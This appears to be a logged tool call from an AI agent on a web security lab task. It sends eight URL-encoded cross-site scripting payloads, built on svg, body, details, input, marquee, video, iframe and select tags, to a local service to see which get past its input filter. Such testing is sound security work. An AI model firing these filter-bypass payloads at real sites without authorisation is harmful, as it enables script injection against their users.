# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check which HTML tags bypass server-side filtering","directly_call_identifier":"xss_tag_bypass_test","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32857","concurrent":8,"max-body-size":8192,"method":"GET","paths":"/page?name=%3Csvg%20onload=alert('XSS')%3E\n/page?name=%3Cbody%20onload=alert('XSS')%3E\n/page?name=%3Cdetails%20open%20ontoggle=alert('XSS')%3E\n/page?name=%3Cinput%20onfocus=alert('XSS')%20autofocus%3E\n/page?name=%3Cmarquee%20onstart=alert('XSS')%3E\n/page?name=%3Cvideo%20src=x%20onerror=alert('XSS')%3E\n/page?name=%3Ciframe%20src=javascript:alert('XSS')%3E\n/page?name=%3Cselect%20onfocus=alert('XSS')%20autofocus%3E","timeout":10}}
```

